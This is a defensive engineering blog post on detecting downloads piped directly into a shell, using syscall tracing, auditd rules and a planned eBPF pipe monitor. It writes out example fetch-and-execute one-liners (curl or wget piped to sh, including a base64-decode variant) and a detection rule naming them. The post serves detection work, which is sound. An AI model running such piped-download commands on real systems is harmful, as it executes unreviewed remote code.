---
layout: post
title: Monitoring Unnamed Pipes with eBPF
permalink: /posts/ebpf-pipemon
tags: [ebpf linux]
---
{% include custom/mermaid.html %}

[https://github.com/ch0mler/ebpf-pipemon](https://github.com/ch0mler/ebpf-pipemon)

There's a particular detection I always wanted to write at Red Canary while working on the
Cloud Workload Protection project: downloading a file and piping directly into a shell.

This is a [well-known bad practice](https://kodekloud.com/blog/is-it-safe-to-pipe-curl-into-bash/), but it's
[incredibly common](https://kubikpixel.github.io/pipeinstall/), especially in Linux malware.

```sh
$ curl example.local | sh
# alternate between curl and wget using shell redirects
$ (curl example.local || wget example.local) | sh
# including base64 decoding
$ curl example.local | base64 -d | sh
```

While this is an easy command to run and interpret as a user, connecting the two sides of the pipe
is actually surprisingly complex. I've already covered how those redirections work in [The Linux Terminal](/linux-overview/terminal),
and we know the [filesystem doesn't have a persistent pipe concept](/linux-overview/linux-filesystem),
so we have to monitor some syscalls and collect some process metadata to stitch everything together.

## Pipes In The Wild

There are a lot of cases where this type of detection is highly relevant, but we don't really realize it.

Many scripting interpreters use unnamed pipes to communicate with their subprocesses:

* Python uses [pipes](https://docs.python.org/3/library/subprocess.html#subprocess.PIPE) in both `Popen` and `subprocess.run`
* Ruby uses [pipes](https://www.rubydoc.info/stdlib/core/IO.pipe) to communicate in `IO.popen` calls
* PHP's [proc_open](https://www.php.net/manual/en/function.proc-open.php) and [popen](https://www.php.net/manual/en/function.popen.php) calls both leverage unnamed pipes

Anytime malware uses shell redirects or direct piping to a shell, we know an unnamed pipe is being used and have an avenue for detection:

* [Mini Shai-Hulud](https://www.trendmicro.com/en_us/research/26/e/analyzing-teampcp-supply-chain-attacks.html) calls Python's `subprocess.run` function
* Palo Alto's Unit42 [has also documented](https://unit42.paloaltonetworks.com/cve-2024-3400/) an exploit campaign where `wget` output is piped to `bash`
* Red Canary [wrote about this technique years ago](https://www.zscaler.com/blogs/cybersecurity-best-practices/rocke-cryptominer) when analyzing
    the Rocke cryptojacking malware, and trawling through several malicious shell scripts found on Pastebin:
    [first]((https://www.zscaler.com/blogs/cybersecurity-best-practices/a-pastebin-scraper-steganography-and-a-persistent-linux-backdoor)),
    [second](https://www.zscaler.com/blogs/cybersecurity-best-practices/frankenstein-was-a-hack-the-copy-paste-cryptominer)
* At a lower level, [Trend Micro has documented](https://www.trendmicro.com/en_us/research/22/c/cyclops-blink-sets-sights-on-asus-routers--.html)
    some malware called Cyclops Blink explicitly calling the `pipe()` glibc function when targeting Asus routers

## Pipe Monitor Requirements

In order to detect this technique, we first need to identify how we want to write our detection,
and then we can back our way into an implementation. Something like:

```py
(src.startswith("curl") || src.startswith("wget")) &&
dst.endswith("sh")
```

This means we need to identify the name of both the `src` process (the pipe writer) and the `dst` process (the pipe reader).

### Pipe Reader/Writer

For every process, the PID should be tracked so we can gather additional metadata in userspace,
and the name can be extracted from the process's [command](https://www.man7.org/linux/man-pages/man5/proc_pid_comm.5.html)
or [pathname](https://www.man7.org/linux/man-pages/man5/proc_pid_exe.5.html).
The direction, on the other hand, needs to be interpreted from the standard file descriptors (STDIN or STDOUT).

We also can't just look at every process's file descriptors and look for a pipe reference,
as that would be too much load on the system; we need to first look for a pipe being created and then monitor who uses it later.
Pipes get created with either the `pipe()` or `pipe2()` syscalls - they are very similar except the latter allows
for some additional control via parameter flags. We don't really care about the type of pipe right now, so we can treat them equally.

### Pipe Creator

The `pipe()` family of syscalls ([man page here](https://www.man7.org/linux/man-pages/man2/pipe.2.html)) returns both ends of the pipe
as two file descriptors. We know the reader process and the writer process each only have access to one end of the pipe, so
neither of those processes can be the pipe originator. That really only leaves one process as our pipe creator: the parent process.

The parent process (in our case likely a shell) creates the pipe with one of these syscalls, then passes either the read end
or write end to the correct child process as a file descriptor, which sets up the correct end using the `dup()` or `dup2()` syscall.
By monitoring this pipe creation process, we can keep state until we see the parent
[fork](https://www.man7.org/linux/man-pages/man2/fork.2.html) or [clone](https://www.man7.org/linux/man-pages/man2/clone.2.html)
a new process and pass the file descriptor to it.

### Pipe Direction

Since the parent process is going to be the originator of our pipe, we also need some way of differentiating the two ends.
The reader end will have its STDIN (`/proc/$PID/fd/0`) replaced with our pipe file descriptor; the writer end will have its
STDOUT (`/proc/$PID/fd/1`) replaced with the other pipe file descriptor.

We could also look at who is connected to STDERR (`/proc/$PID/fd/2`) or any other file descriptor, but best to start simple
and focus on just one reader and one writer. If we were building this into a broader EDR sensor, it may make sense to be more comprehensive.

### Process Metadata

Endpoint detection needs to provide a lot more than just a pipe creation and some process names,
so we should try to collect more process metadata. If we are analyzing our own alert, we'll
probably ask some variation of the following questions:

* Did any process run from an unusual directory? We need **process paths**
* What URL did curl/wget interact with? We need the **reader's command line** to identify the full URL
* What did our host actually connect to? We need the **network connection(s)**  that the read/writer initiated
* What did the shell process do with the data? We need the **writer's command line** to interpret its behavior
* Why did the parent process spawn the children? We need the **parent's command line** to possibly identify a cause
* What system access did this activity have? We need the **user and group IDs** of every process involved
* (Bonus) What other processes might be related to this activity? We could gather the **cgroup** of every process involved

All this is enrichment to our initial data; it's important to operationalize this type of detection,
but technically none of it is *necessary*. If the procfs is unavailable, or if the process ends before
we can collect all this data, then that is ok; we'll just treat this as best-effort.

Additionally, while this is more state tracking than metadata, we also need to track when processes exit or
pipes are closed. This helps us avoid mixups if process PIDs or pipe IDs are reused.

### Triggering an Example

We can easily trigger this locally with Python's built-in `http.server` command and `curl`.
Create a shell script named `test.sh` or whatever with a single `whoami` command in it.

Run the Python server with `python -m http.server` to start serving files up
on `http://localhost:8000`, and download/pipe/execute our new script:

```sh
$ curl http://127.0.0.1:8000/test.sh | bash -
```

This should result in process activity like the following:

```txt
bash shell
├── creates pipe: read end fd 3, write end fd 4
├── curl
│   ├── stdout → pipe write end (fd 4) via dup2
│   └── connects to 127.0.0.1:8000 for /test.sh
└── bash
    ├── stdin ← pipe read end (fd 3) via dup2
    └── runs whoami
```

#### Audit Log Validation

A few simple auditd syscall rules shows us all the data we need, but it can be difficult to review
and relate all of them. Here's my local custom ruleset for this test:

```txt
-a always,exit -F arch=b64 -S execve -S execveat -k process_creation
-a always,exit -F arch=b64 -S connect -k netconn
-a always,exit -F arch=b64 -S dup -S dup2 -k fd_dup
-a always,exit -F arch=b64 -S pipe -S pipe2 -k pipe_creation
```

Running this, and then reviewing the output, shows the following program flow:

```mermaid
flowchart LR
    shell["bash shell<br/>PID 156796<br/>TTY pts5"]
    pipe(("<br/>pipe2() returns fds [3, 4]<br/>"))
    curl["curl<br/>PID 156930<br/>execve() · "]
    bash["bash -<br/>PID 156931<br/>execve() · "]
    server["127.0.0.1:8000"]
    whoami["whoami<br/>PID 156933<br/>execve() · "]

    shell -->|"spawns"| curl
    shell -->|"spawns"| bash
    shell -->|"pipe2() returns fds [3, 4]"| pipe
    curl -->|"dup2(4, 1) <br/>stdout to pipe"| pipe
    pipe -->|"dup2(3, 0) br/>pipe to stdin"| bash
    curl -->|"connect()"| server
    bash -->|"parent PID 156931<br/>execve()"| whoami
```

### Final Requirements

Now we know we need:

* The process creating the pipe via `pipe()` and `pipe2()` syscalls
* The child processes receiving the pipe descriptors via `dup()` or `dup2()` syscalls
* The child process's standard input and standard output
* Process names from `comm` or `exe` values

It would also be really nice to have:

* Process PIDs so we can extract additional metadata in user space
* User and Group IDs from `status` or `loginuid` procfs entries
* Network connections via `connect()` syscall
* Process `cgroup` entries to provide additional context and possibly related processes

## Developing the Pipe Monitor

We could just keep the audit rules we have and detect on them, but that's going to be quite noisy.
Nearly every process stemming from a shell, including scheduled tasks and non-interactive processes,
will invoke `pipe` and `dup` syscalls. Additionally, based on personal experience, simply monitoring all
`connect` and `execve` calls on a server can exhaust disk usage very quickly - especially a public facing one.

Instead of using the auditd service, a lot of sensors have been rebuilt in the last ~5 years using eBPF.
This lets them have greater visibility into the system using a safe language that provides the same level of
access as kernel modules without the danger of running privileged code unabated. With eBPF, we can install
hooks on our syscalls and track how pipes are used in shell commands.  

## MITRE ATT&CK References

* [ATT&CK Technique T1559: Inter-Process Communication](https://attack.mitre.org/techniques/T1559/)
* [Detect Abuse of Inter-Process Communication (T1559)](https://attack.mitre.org/detectionstrategies/DET0493/)
* [ATT&CK Data Components: Named Pipe Metadata](https://attack.mitre.org/datacomponents/DC0048/)
    * Notice there is no "unnamed pipe" data component - a blind spot!
